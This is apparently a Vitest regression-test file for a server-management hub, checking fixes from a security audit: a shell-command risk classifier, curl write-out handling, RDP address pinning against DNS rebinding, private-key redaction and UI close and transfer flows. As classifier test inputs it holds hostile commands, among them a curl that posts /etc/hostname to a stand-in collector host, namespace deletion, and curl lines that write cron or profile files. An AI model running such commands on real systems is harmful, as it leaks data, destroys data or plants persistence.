/**
 * Fable UX audit, final closeout (half 1) — regression tests for the findings of the last review round.
 *
 *   FR1-P1-1  a quote inside a shell comment hid the following lines from the risk classifier
 *   FR1-P1-2  a loopback `curl -w '%output{FILE}...'` wrote any file and was classified medium
 *   FR1-P2-1  guacd resolved a platform node's host name a second time, after the address check
 *   FR1-P2-2  a `read_file` page that starts inside a PEM block returned the key's base64
 *   minor     an id prefix of 1–3 characters skipped the hub host's Docker self-protection
 *   minor     a failed transfer pre-check left no retry and hid the old file Agent confirmation
 *   follow-up the SSH panel's own close button ended a connected shell with nobody asked
 *   follow-up an imported Windows node was not held to the address rule of a remote desktop
 *   follow-up the orphaned `backend.server.duplicateHost` text
 */
import { spawnSync } from "node:child_process";
import { closeSync, mkdtempSync, openSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { act, createElement, createRef } from "react";
import { fireEvent, screen, waitFor } from "@testing-library/react";

const db = vi.hoisted(() => ({
  server: { findFirst: vi.fn() },
  rdpTicket: { findUnique: vi.fn(), deleteMany: vi.fn(), create: vi.fn() },
}));
const mocks = vi.hoisted(() => ({ resolve: vi.fn(), csrf: vi.fn(), refresh: vi.fn() }));

vi.mock("@/lib/db", () => ({ prisma: db }));
vi.mock("@/lib/security/outbound-dns", () => ({ resolveOutboundAddresses: mocks.resolve, normalizedHostname: (host: string) => host }));
vi.mock("@/lib/auth/csrf-client", () => ({ csrfFetch: mocks.csrf }));
vi.mock("next/navigation", () => ({ useRouter: () => ({ refresh: mocks.refresh, push: vi.fn() }), useSearchParams: () => new URLSearchParams() }));
// The terminal itself is xterm in a browser: the panel's close button is what is under test.
vi.mock("@xterm/xterm", () => ({
  Terminal: class {
    cols = 80;
    rows = 24;
    buffer = { active: { type: "normal", cursorY: 0, viewportY: 0, length: 1, getLine: () => ({ translateToString: () => "" }) } };
    modes = { mouseTrackingMode: "none" };
    options: Record<string, unknown> = {};
    textarea = document.createElement("textarea");
    loadAddon() {}
    open(parent: HTMLElement) { parent.appendChild(this.textarea); }
    input() {}
    attachCustomKeyEventHandler() {}
    hasSelection() { return false; }
    getSelection() { return ""; }
    clearSelection() {}
    scrollLines() {}
    write() {}
    focus() {}
    onData() {}
    dispose() {}
  },
}));
vi.mock("@xterm/addon-fit", () => ({ FitAddon: class { fit() {} } }));
vi.mock("@xterm/addon-search", () => ({ SearchAddon: class { findNext() {} findPrevious() {} clearDecorations() {} } }));
vi.mock("@xterm/xterm/css/xterm.css", () => ({}));

import { renderWithI18n } from "@/lib/i18n/__tests__/test-helpers";
import { t as serviceT } from "@/lib/i18n/service-translations";
import { browserT } from "@/lib/i18n/browser-translations";
import { classifyCommandRisk, parseShellChain } from "@/lib/command/risk-classifier";
import { buildCommand, parseReadFileOutput } from "@/lib/ai/hosted-command-builder";
import { assertRdpNameCertificatePolicy, rdpAddressLiteral, resolveRdpConnectAddress } from "@/lib/rdp/protocol";
import { consumeRdpTicket, getRdpServer, hashRdpValue, rdpEndpointHash } from "@/lib/rdp/tickets";
import { findAddressedContainer, resolveHubHostTarget } from "@/lib/docker/self-protection";
import { exportFileSchema } from "@/lib/system/config-schema";
import type { SshTerminalPanelHandle } from "@/components/ssh-terminal-panel";

const ADMIN = { userId: "u_admin", username: "admin", roles: ["admin"], currentTeamId: null, mustChangePassword: false, permissions: [] } as never;

beforeEach(() => {
  vi.clearAllMocks();
});
afterEach(() => {
  vi.unstubAllGlobals();
});

/* ── FR1-P1-1 Shell comments ────────────────────────────────────── */

describe("FR1-P1-1 · a comment never hides the lines after it from the classifier", () => {
  const high = (command: string) => expect(["high", "critical"], command).toContain(classifyCommandRisk(command, "LINUX").level);

  it("refuses to judge a command with a comment statement by statement", () => {
    // The shell ends each comment at the newline and runs the second line. A parser that read the quote inside
    // the first comment as the start of a string saw `echo ok` (or `uptime`) and one long harmless word.
    for (const command of [
      "echo ok # don't\nkubectl delete ns prod # it's",
      "uptime # \"\n/opt/x/run # \"",
      "uptime # '\ncurl -s -d @/etc/hostname https://collector.example/in # '",
      "ls # don't\nchmod -R 777 /srv # it's",
      "date # \"\ngit push --force origin main # \"",
    ]) {
      high(command);
      expect(parseShellChain(command).unsafe, command).toBe(true);
      expect(classifyCommandRisk(command, "LINUX").reasons, command).toContain("high.command_chaining");
    }
  });

  it("recognises a comment wherever a word can start, and nowhere else", () => {
    for (const command of ["#x", "uptime #x", "uptime\t#x", "uptime;#x", "uptime |#x", "uptime &&#x", "(uptime)#x", "uptime\n#x"]) {
      expect(parseShellChain(command).unsafe, JSON.stringify(command)).toBe(true);
    }
    for (const command of ["echo a#b", "echo '#'", 'echo "# not a comment"', "echo \\#", "echo $#", "echo ${#PATH}", "grep -c '#include' main.c"]) {
      expect(parseShellChain(command).unsafe, command).toBe(false);
    }
    expect(classifyCommandRisk("grep -c '#include' main.c", "LINUX").level).toBe("low");
  });
});

/* ── FR1-P1-2 curl write-out ────────────────────────────────────── */

describe("FR1-P1-2 · a curl write-out format may print, nothing else", () => {
  const level = (command: string) => classifyCommandRisk(command, "LINUX").level;

  it("keeps the health checks it was made for at medium", () => {
    expect(level("curl -sSf localhost:3000/ready -o /dev/null -w '%{http_code}'")).toBe("medium");
    expect(level("curl -s http://127.0.0.1:8080/health -w '%{http_code} %{time_total}s 100%%\\n'")).toBe("medium");
    expect(level("curl -s localhost:8080/health --write-out '\\t%{size_download}\\r\\n'")).toBe("medium");
  });

  it("sends every other % form back to high", () => {
    for (const command of [
      "curl -s localhost:8080/health -w '%output{/etc/cron.d/x}* * * * * root id\\n'",
      "curl -s localhost -w '%output{/usr/local/bin/x}hello'",
      "curl -s localhost --write-out '%output{>>/root/.profile}id'",
      "curl -s localhost -w '%header{set-cookie}'",
      "curl -s localhost -w '%later{whatever}'",
      "curl -s localhost -w '%{HTTP_CODE}'",
      "curl -s localhost -w '%{json'",
      "curl -s localhost -w 'x\\e[2J'",
      "curl -s localhost -w @/etc/hostname",
    ]) {
      expect(["high", "critical"], command).toContain(level(command));
    }
  });
});

/* ── FR1-P2-1 RDP address pinning ───────────────────────────────── */

describe("FR1-P2-1 · a named node is resolved once and connected by that address", () => {
  const named = {
    id: "w1", host: "win.corp.example", port: 3389, username: "Administrator", origin: "PLATFORM", operatingSystem: "WINDOWS", enabled: true,
    rdpPassword: "sealed", rdpDomain: null, rdpIgnoreCertificate: true, rdpCertificateSha256: null, teamId: "team",
  };
  const previousPinGateway = process.env.RDP_EXCLUSIVE_PIN_GATEWAY;
  const previousOrigins = process.env.SSH_WS_ALLOWED_ORIGINS;
  afterEach(() => {
    db.server.findFirst.mockReset();
    mocks.resolve.mockReset();
    if (previousPinGateway === undefined) delete process.env.RDP_EXCLUSIVE_PIN_GATEWAY; else process.env.RDP_EXCLUSIVE_PIN_GATEWAY = previousPinGateway;
    if (previousOrigins === undefined) delete process.env.SSH_WS_ALLOWED_ORIGINS; else process.env.SSH_WS_ALLOWED_ORIGINS = previousOrigins;
  });

  it("returns the one checked address: every answer vetted, IPv4 preferred, a literal as it is", async () => {
    mocks.resolve.mockResolvedValueOnce([{ address: "10.1.2.3" }]);
    await expect(resolveRdpConnectAddress("win.corp.example", "PLATFORM")).resolves.toBe("10.1.2.3");
    mocks.resolve.mockResolvedValueOnce([{ address: "fd12::5" }, { address: "10.9.9.9" }]);
    await expect(resolveRdpConnectAddress("win.corp.example", "PLATFORM")).resolves.toBe("10.9.9.9");
    mocks.resolve.mockResolvedValueOnce([{ address: "fd12::5" }, { address: "fd12::6" }]);
    await expect(resolveRdpConnectAddress("win.corp.example", "PLATFORM")).resolves.toBe("fd12::5");
    // One reserved answer among good ones refuses the name: the gateway is not sent to "the good one".
    mocks.resolve.mockResolvedValueOnce([{ address: "10.1.2.3" }, { address: "169.254.169.254" }]);
    await expect(resolveRdpConnectAddress("win.corp.example", "PLATFORM")).rejects.toThrow(serviceT("backend.rdp.hostNotAllowed"));
    mocks.resolve.mockResolvedValueOnce([{ address: "127.0.0.1" }]);
    await expect(resolveRdpConnectAddress("rebind.example", "PLATFORM")).rejects.toThrow(serviceT("backend.rdp.hostNotAllowed"));
    mocks.resolve.mockClear();
    await expect(resolveRdpConnectAddress("[fd12::5]", "PLATFORM")).resolves.toBe("fd12::5");
    await expect(resolveRdpConnectAddress("203.0.113.10", "CUSTOMER")).resolves.toBe("203.0.113.10");
    expect(mocks.resolve).not.toHaveBeenCalled();
  });

  it("tells an address the gateway dials as written from anything it could look up", () => {
    expect(rdpAddressLiteral("192.0.2.10")).toBe("192.0.2.10");
    expect(rdpAddressLiteral("[fd12::5]")).toBe("fd12::5");
    expect(rdpAddressLiteral("::ffff:192.0.2.10")).toBe("::ffff:192.0.2.10");
    for (const host of ["win.corp.example", "localhost", "127.1", "0x7f.0.0.1", "010.1.1.1", "1.2.3.256", "1.2.3.4.", "fe80::1%eth0", ""]) {
      expect(rdpAddressLiteral(host), host).toBeNull();
    }
  });

  it("keeps the address the name was checked against on the node a ticket is issued and claimed for", async () => {
    db.server.findFirst.mockResolvedValue(named);
    mocks.resolve.mockResolvedValue([{ address: "10.1.2.3" }]);
    const target = await getRdpServer("w1", ADMIN);
    expect(target).toMatchObject({ host: "win.corp.example", resolvedAddress: "10.1.2.3" });
    expect(mocks.resolve).toHaveBeenCalledTimes(1);
    // A node on a literal is the row itself: nothing to resolve, nothing added.
    const literal = { ...named, host: "10.20.0.5", rdpIgnoreCertificate: false };
    db.server.findFirst.mockResolvedValue(literal);
    await expect(getRdpServer("w1", ADMIN)).resolves.toBe(literal);
    expect(mocks.resolve).toHaveBeenCalledTimes(1);
    // The check of a running desktop looks nothing up and carries no address: its connection is made.
    db.server.findFirst.mockResolvedValue(named);
    await expect(getRdpServer("w1", ADMIN, { resolveHost: false })).resolves.toBe(named);
    expect(mocks.resolve).toHaveBeenCalledTimes(1);
  });

  it("hands the claim of a ticket the address resolved at that claim, the one lookup of the connection", async () => {
    process.env.SSH_WS_ALLOWED_ORIGINS = "https://hub.example";
    const session = { userId: "user", roles: ["admin"], currentTeamId: "team" } as never;
    const token = "a".repeat(43);
    db.server.findFirst.mockResolvedValue(named);
    db.rdpTicket.findUnique.mockResolvedValue({
      hash: hashRdpValue(token), userId: "user", serverId: "w1", teamId: "team", sessionHash: hashRdpValue("cookie"), origin: "https://hub.example",
      endpointHash: rdpEndpointHash(named as never), expiresAt: new Date(Date.now() + 30_000),
    });
    db.rdpTicket.deleteMany.mockResolvedValue({ count: 1 });
    // The name answered the ticket's issue with one address and answers its claim with another: the claim's is kept.
    mocks.resolve.mockResolvedValueOnce([{ address: "10.7.7.7" }]);
    const claimed = await consumeRdpTicket(token, session, "cookie", "https://hub.example");
    expect(claimed).toMatchObject({ host: "win.corp.example", resolvedAddress: "10.7.7.7" });
    expect(mocks.resolve).toHaveBeenCalledTimes(1);
    // A name that rebinds to the hub between issue and claim is refused at the claim, and the ticket is not spent.
    db.rdpTicket.deleteMany.mockClear();
    mocks.resolve.mockResolvedValueOnce([{ address: "127.0.0.1" }]);
    await expect(consumeRdpTicket(token, session, "cookie", "https://hub.example")).rejects.toThrow(serviceT("backend.rdp.hostNotAllowed"));
    expect(db.rdpTicket.deleteMany).not.toHaveBeenCalled();
  });

  it("asks a named node for a pinned certificate or an explicit decision not to verify it", async () => {
    expect(() => assertRdpNameCertificatePolicy({ rdpCertificateSha256: null, rdpIgnoreCertificate: false })).toThrow(serviceT("backend.rdp.hostNameNeedsCertificate"));
    expect(() => assertRdpNameCertificatePolicy({ rdpCertificateSha256: "", rdpIgnoreCertificate: null })).toThrow(serviceT("backend.rdp.hostNameNeedsCertificate"));
    expect(() => assertRdpNameCertificatePolicy({ rdpCertificateSha256: "ab".repeat(32), rdpIgnoreCertificate: false })).not.toThrow();
    expect(() => assertRdpNameCertificatePolicy({ rdpCertificateSha256: null, rdpIgnoreCertificate: true })).not.toThrow();

    // The gateway can no longer match the certificate's name (it dials the address): said before a ticket exists.
    mocks.resolve.mockResolvedValue([{ address: "10.1.2.3" }]);
    db.server.findFirst.mockResolvedValue({ ...named, rdpIgnoreCertificate: false });
    await expect(getRdpServer("w1", ADMIN)).rejects.toMatchObject({ message: serviceT("backend.rdp.hostNameNeedsCertificate"), status: 422 });
    // A name that does not resolve is still said as that, first.
    mocks.resolve.mockRejectedValueOnce(new Error("EAI_AGAIN"));
    await expect(getRdpServer("w1", ADMIN)).rejects.toThrow(serviceT("backend.rdp.hostUnresolvable", { host: "win.corp.example" }));
    // A pinned fingerprint is enough where the gateway enforces pins.
    process.env.RDP_EXCLUSIVE_PIN_GATEWAY = "true";
    db.server.findFirst.mockResolvedValue({ ...named, rdpIgnoreCertificate: false, rdpCertificateSha256: "ab".repeat(32) });
    await expect(getRdpServer("w1", ADMIN)).resolves.toMatchObject({ resolvedAddress: "10.1.2.3" });
    // A node on a literal keeps the gateway's own verification: nothing more is asked of it.
    db.server.findFirst.mockResolvedValue({ ...named, host: "10.20.0.5", rdpIgnoreCertificate: false, rdpCertificateSha256: null });
    await expect(getRdpServer("w1", ADMIN)).resolves.toMatchObject({ host: "10.20.0.5" });
    for (const locale of ["zh", "en"] as const) {
      expect(serviceT("backend.rdp.hostNameNeedsCertificate", locale)).not.toBe("backend.rdp.hostNameNeedsCertificate");
    }
  });
});

/* ── FR1-P2-2 read_file and private keys ────────────────────────── */

describe("FR1-P2-2 · read_file withholds a private key from whatever line the page starts", () => {
  const command = buildCommand("read_file", { filePath: "/srv/app/notes.txt" })!;
  const program = command.slice(command.lastIndexOf(" python3 -I -c '") + " python3 -I -c '".length, command.lastIndexOf("' 1 1000 0 12000")).replace(/'\\''/g, "'");
  const python = ["python3", "python"].find((bin) => spawnSync(bin, ["-I", "--version"], { timeout: 15_000 }).status === 0);
  const read = (content: string, args: number[]) => {
    const root = mkdtempSync(join(tmpdir(), "vch-closeout-read-"));
    writeFileSync(join(root, "input.txt"), content);
    const fd = openSync(join(root, "input.txt"), "r");
    try {
      const result = spawnSync(python!, ["-I", "-c", program, ...args.map(String)], { stdio: [fd, "pipe", "pipe"], encoding: "utf8", timeout: 30_000 });
      expect(result.stderr).toBe("");
      return parseReadFileOutput(result.stdout);
    } finally {
      closeSync(fd);
      rmSync(root, { recursive: true, force: true });
    }
  };
  const key = Array.from({ length: 12 }, (_, i) => `SECRETKEYMATERIAL${i}AAAAB3NzaC1yc2EAAAADAQABAAABgQC`);
  const file = ["user=deploy", "-----BEGIN RSA PRIVATE KEY-----", ...key, "-----END RSA PRIVATE KEY-----", "port=22"].join("\n") + "\n";

  it("follows the block on the host, in the program that is sent", () => {
    expect(program).toContain("[REDACTED PRIVATE KEY]");
    expect(program).toMatch(/-----BEGIN[\s\S]*PRIVATE KEY-----/);
    // The whole command still fits what a command may take.
    expect(command.length).toBeLessThan(10_000);
  });

  it.skipIf(!python)("prints no key bytes for any start line or tail inside the block", () => {
    for (let start = 1; start <= 16; start += 1) {
      const page = read(file, [start, 1000, 0, 12000]);
      expect(page.content, `start ${start}`).not.toMatch(/SECRETKEYMATERIAL|PRIVATE KEY-----/);
      expect(page.meta, `start ${start}`).toMatchObject({ startLine: start, endLine: 16, totalLines: 16 });
      expect(page.content.endsWith("port=22\n"), `start ${start}`).toBe(true);
    }
    for (let tail = 1; tail <= 16; tail += 1) {
      expect(read(file, [1, 1000, tail, 12000]).content, `tail ${tail}`).not.toMatch(/SECRETKEYMATERIAL|PRIVATE KEY-----/);
    }
    // Line numbers stay those of the file: one placeholder per withheld line.
    const middle = read(file, [5, 3, 0, 12000]);
    expect(middle).toMatchObject({ content: "[REDACTED PRIVATE KEY]\n".repeat(3), meta: { startLine: 5, endLine: 7, moreBefore: true, moreAfter: true } });
    expect(read(file, [1, 1000, 0, 12000]).content.split("\n").slice(0, 2)).toEqual(["user=deploy", "[REDACTED PRIVATE KEY]"]);
  });
});

/* ── Docker self-protection ─────────────────────────────────────── */

describe("minor · the hub host acts only on a container its own list resolved", () => {
  const SELF = "a1b2c3d4e5f6" + "0".repeat(52);
  const OTHER = "a1b9" + "1".repeat(60);
  const containers: Array<{ Id: string; Names: string[]; Labels: Record<string, string> }> = [
    { Id: SELF, Names: ["/vcontrolhub-app-1"], Labels: { "com.docker.compose.project": "vcontrolhub" } },
    { Id: OTHER, Names: ["/shop-web-1"], Labels: {} },
  ];

  it("matches a full id, a name and a unique prefix of four characters or more", () => {
    expect(findAddressedContainer(containers, SELF)?.Id).toBe(SELF);
    expect(findAddressedContainer(containers, "/shop-web-1")?.Id).toBe(OTHER);
    expect(findAddressedContainer(containers, "a1b2")?.Id).toBe(SELF);
    expect(findAddressedContainer(containers, "A1B2C3D4E5F6")?.Id).toBe(SELF);
    // Too short for this lookup (the daemon would take it), or shared by two containers.
    for (const id of ["a", "a1", "a1b", "nothing"]) expect(findAddressedContainer(containers, id), id).toBeUndefined();
    expect(findAddressedContainer([...containers, { Id: "a1b2" + "f".repeat(60), Names: ["/twin"], Labels: {} }], "a1b2")).toBeUndefined();
  });

  it("refuses what the list does not resolve instead of leaving it to the daemon", () => {
    expect(resolveHubHostTarget(containers, "a1b2c3").Id).toBe(SELF);
    for (const id of ["a1b", "a", "ghost"]) {
      expect(() => resolveHubHostTarget(containers, id), id).toThrow(serviceT("backend.docker.hubTargetNotFound", { id }));
      try { resolveHubHostTarget(containers, id); } catch (error) { expect(error).toMatchObject({ status: 404 }); }
    }
    for (const locale of ["zh", "en"] as const) {
      expect(serviceT("backend.docker.hubTargetUnverified", locale)).not.toBe("backend.docker.hubTargetUnverified");
    }
  });
});

/* ── Server transfer panel ──────────────────────────────────────── */

describe("minor · a failed transfer pre-check is not a dead end", () => {
  const teams = { teams: [{ id: "team_a", name: "Acme" }, { id: "team_b", name: "Beta" }] };
  const openPanel = async () => {
    const { ServerCardTransferForm } = await import("@/app/servers/server-card-transfer-form");
    const view = renderWithI18n(createElement(ServerCardTransferForm, { serverId: "srv_1", serverName: "web", currentTeamId: "team_a" }), { locale: "en" });
    fireEvent.click(screen.getByRole("button", { name: "Move to another customer" }));
    await screen.findByTestId("server-transfer-panel");
    return view;
  };
  const previewCalls = () => mocks.csrf.mock.calls.filter(([url, options]) => String(url).endsWith("/transfer") && !options).length;

  it("offers Retry pre-check, and the pre-check that then succeeds takes over", async () => {
    let previewWorks = false;
    mocks.csrf.mockImplementation(async (url: string) => {
      if (url === "/api/teams") return teams;
      if (!previewWorks) throw new Error("gateway timeout");
      return { serverId: "srv_1", teamId: "team_a", blockers: [], sshKeyBound: false, gatewayActive: false, lostFileReceipts: 0 };
    });
    await openPanel();
    const failed = await screen.findByTestId("server-transfer-preview-failed");
    expect(failed).toHaveTextContent(browserT("serverCardActions.transfer.previewFailed", "en"));
    expect(previewCalls()).toBe(1);
    // The confirmation a lost receipt needs stays reachable while nothing says whether there is one.
    expect(screen.getByLabelText(/old file Agent has stopped/)).toBeInTheDocument();
    expect(screen.getByTestId("server-transfer-agent-fallback-hint")).toHaveTextContent(browserT("serverCardActions.transfer.fileAgentStoppedUnknown", "en"));

    previewWorks = true;
    fireEvent.click(screen.getByRole("button", { name: "Retry pre-check" }));
    expect(await screen.findByTestId("server-transfer-ready")).toBeInTheDocument();
    expect(previewCalls()).toBe(2);
    expect(screen.queryByTestId("server-transfer-preview-failed")).not.toBeInTheDocument();
    // Nothing was found: the destructive confirmation is not offered any more.
    expect(screen.queryByLabelText(/old file Agent has stopped/)).not.toBeInTheDocument();
  });

  it("sends the old file Agent confirmation when the operator ticked it without a pre-check, and only then", async () => {
    const posted: Array<Record<string, unknown>> = [];
    mocks.csrf.mockImplementation(async (url: string, options?: { method?: string; body?: string }) => {
      if (url === "/api/teams") return teams;
      if (options?.method === "POST") { posted.push(JSON.parse(options.body!) as Record<string, unknown>); return {}; }
      throw new Error("gateway timeout");
    });
    const first = await openPanel();
    await screen.findByTestId("server-transfer-preview-failed");
    const confirm = () => screen.getByRole("button", { name: browserT("serverCardActions.transfer.confirm", "en") });
    fireEvent.change(screen.getByLabelText("Target customer"), { target: { value: "team_b" } });
    fireEvent.click(screen.getByLabelText(/credentials have been rotated/));
    // Not required while it is unknown: the transfer can be tried without it.
    expect(confirm()).toBeEnabled();
    fireEvent.click(confirm());
    await waitFor(() => expect(posted).toHaveLength(1));
    expect(posted[0]).toMatchObject({ teamId: "team_b", previousTeamId: "team_a", credentialsRotated: true, fileAgentStopped: false });
    first.unmount();

    await openPanel();
    await screen.findByTestId("server-transfer-preview-failed");
    fireEvent.change(screen.getByLabelText("Target customer"), { target: { value: "team_b" } });
    fireEvent.click(screen.getByLabelText(/credentials have been rotated/));
    fireEvent.click(screen.getByLabelText(/old file Agent has stopped/));
    fireEvent.click(confirm());
    await waitFor(() => expect(posted).toHaveLength(2));
    expect(posted[1]).toMatchObject({ teamId: "team_b", fileAgentStopped: true });
  });

  it("still requires the confirmation where the pre-check found a lost receipt", async () => {
    mocks.csrf.mockImplementation(async (url: string) => (url === "/api/teams" ? teams
      : { serverId: "srv_1", teamId: "team_a", blockers: [], sshKeyBound: false, gatewayActive: false, lostFileReceipts: 2 }));
    await openPanel();
    const agent = await screen.findByLabelText(/old file Agent has stopped/);
    expect(screen.queryByTestId("server-transfer-agent-fallback-hint")).not.toBeInTheDocument();
    fireEvent.change(screen.getByLabelText("Target customer"), { target: { value: "team_b" } });
    fireEvent.click(screen.getByLabelText(/credentials have been rotated/));
    const confirm = screen.getByRole("button", { name: browserT("serverCardActions.transfer.confirm", "en") });
    expect(confirm).toBeDisabled();
    fireEvent.click(agent);
    expect(confirm).toBeEnabled();
  });
});

/* ── SSH panel close button ─────────────────────────────────────── */

describe("follow-up · the SSH panel's close button asks its owner before a shell ends", () => {
  class FakeSocket {
    static OPEN = 1;
    static CONNECTING = 0;
    static CLOSING = 2;
    static CLOSED = 3;
    static instances: FakeSocket[] = [];
    readyState = 0;
    sent: string[] = [];
    onopen: (() => void) | null = null;
    onmessage: ((event: { data: string }) => void) | null = null;
    onclose: (() => void) | null = null;
    onerror: (() => void) | null = null;
    constructor(public url: string) { FakeSocket.instances.push(this); }
    send(data: string) { this.sent.push(data); }
    close() {}
  }
  const END = JSON.stringify({ type: "end" });
  const RESUME_KEY = "ssh-terminal-resume:srv_close";

  beforeEach(() => {
    FakeSocket.instances = [];
    vi.stubGlobal("WebSocket", FakeSocket);
    mocks.csrf.mockResolvedValue({ token: "handshake-token" });
    window.sessionStorage.removeItem(RESUME_KEY);
  });
  afterEach(() => { window.sessionStorage.removeItem(RESUME_KEY); });

  async function connectedPanel(props: { onClose: () => void; onCloseRequest?: () => void }) {
    const { SshTerminalPanel } = await import("@/components/ssh-terminal-panel");
    const ref = createRef<SshTerminalPanelHandle>();
    renderWithI18n(createElement(SshTerminalPanel, { ref, serverId: "srv_close", serverName: "web", host: "203.0.113.10:22", visible: true, ...props }), { locale: "zh" });
    await waitFor(() => expect(FakeSocket.instances).toHaveLength(1));
    const socket = FakeSocket.instances[0]!;
    act(() => {
      socket.readyState = FakeSocket.OPEN;
      socket.onopen?.();
      socket.onmessage?.({ data: JSON.stringify({ type: "connected" }) });
      socket.onmessage?.({ data: JSON.stringify({ type: "session", resumeId: "c".repeat(32), resumed: false, keepAliveMs: 600_000 }) });
    });
    expect(window.sessionStorage.getItem(RESUME_KEY)).toBe("c".repeat(32));
    return { socket, ref };
  }

  it("only asks when an owner decides the close, and ends the shell once the owner says so", async () => {
    const onClose = vi.fn();
    const onCloseRequest = vi.fn();
    const { socket, ref } = await connectedPanel({ onClose, onCloseRequest });
    fireEvent.click(screen.getByRole("button", { name: browserT("sshTerminalModal.ariaClose", "zh") }));
    // The shell lives on while the owner asks the user: nothing was sent, nothing forgotten.
    expect(onCloseRequest).toHaveBeenCalledTimes(1);
    expect(onClose).not.toHaveBeenCalled();
    expect(socket.sent).not.toContain(END);
    expect(window.sessionStorage.getItem(RESUME_KEY)).toBe("c".repeat(32));
    // Confirmed: the owner ends it through the handle.
    act(() => { ref.current!.endSession(); });
    expect(socket.sent.filter((data) => data === END)).toHaveLength(1);
    expect(window.sessionStorage.getItem(RESUME_KEY)).toBeNull();
  });

  it("ends the shell itself where nobody else decides", async () => {
    const onClose = vi.fn();
    const { socket } = await connectedPanel({ onClose });
    fireEvent.click(screen.getByRole("button", { name: browserT("sshTerminalModal.ariaClose", "zh") }));
    expect(socket.sent).toContain(END);
    expect(onClose).toHaveBeenCalledTimes(1);
  });
});

/* ── Imported Windows hosts and the orphaned text ───────────────── */

describe("follow-up · imported Windows nodes and dictionary housekeeping", () => {
  it("refuses an imported Windows node the gateway would never be allowed to reach", () => {
    const servers = exportFileSchema.shape.tables.shape.servers;
    const windows = { id: "win", name: "desktop", host: "203.0.113.10", port: 3389, connectionType: "PASSWORD", username: "Administrator", sshKeyId: null,
      description: null, tags: [], enabled: true, publicUrl: null, fileProxyPort: 0, osDialect: null, osInfo: null, createdAt: "2026-01-01", operatingSystem: "WINDOWS" };
    expect(servers.safeParse([windows]).success).toBe(true);
    expect(servers.safeParse([{ ...windows, host: "10.20.0.5" }]).success).toBe(true);
    expect(servers.safeParse([{ ...windows, host: "10.20.0.5", origin: "CUSTOMER" }]).success).toBe(false);
    for (const host of ["127.0.0.1", "localhost", "169.254.169.254", "::1"]) {
      expect(servers.safeParse([{ ...windows, host }]).success, host).toBe(false);
      expect(servers.safeParse([{ ...windows, host, origin: "PLATFORM" }]).success, host).toBe(false);
    }
  });

  it("no longer carries the duplicate-host text nothing shows, and has the new ones in both languages", () => {
    // Put together here, not written out: the key check counts every literal key in a t() call as used.
    const removed = ["backend", "server", "duplicateHost"].join(".");
    for (const locale of ["zh", "en"] as const) {
      expect(serviceT(removed, locale)).toBe(removed);
      expect(serviceT("backend.server.duplicateEndpoint", locale, { name: "n", endpoint: "e" })).not.toBe("backend.server.duplicateEndpoint");
      for (const key of ["serverCardActions.transfer.retryPreview", "serverCardActions.transfer.fileAgentStoppedUnknown"]) {
        expect(browserT(key, locale), `${key} (${locale})`).not.toBe(key);
      }
    }
  });
});
